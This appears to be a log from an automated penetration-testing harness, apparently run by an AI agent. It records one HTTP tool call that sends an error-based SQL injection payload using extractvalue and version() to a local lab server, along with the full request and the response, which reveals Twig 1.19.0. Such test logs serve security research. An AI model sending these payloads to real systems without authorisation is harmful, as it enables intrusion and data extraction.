# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: sqli_error_based_test
- **Call ID**: 3ENYQnu72j0vpI19mHJBzhuOLBM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=test' AND extractvalue(1,concat(0x7e,version()))-- -
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/)
[info] request packet (314 bytes):
POST / HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 75
Content-Type: application/x-www-form-urlencoded

name=test%27+AND+extractvalue%281%2Cconcat%280x7e%2Cversion%28%29%29%29--+-
[info] remote 127.0.0.1:8080 is open
[info] dns: 210ns, connect: 351.47µs, server: 8.118258ms, total: 8.76136ms
[info] response: HTTP/1.1 200 OK (body size: 225)
[info] request packet [size:314] saved to /home/djx/yakit-projects/temp/http-request-1365663992.txt
[info] response packet [size:423] saved to /home/djx/yakit-projects/temp/http-response-2471368857.txt
[info] response packet (423 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 02:08:01 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 225

<strong>test' AND extractvalue(1,concat(0x7e,version()))-- - is in stock! Come back and test another one. </strong><br/>Twig version: 1.19.0<br/>Loaded extension: core, escaper, optimizer<br/><br/><a href="index.php">Back</a>
``````````

## STDERR

(empty)
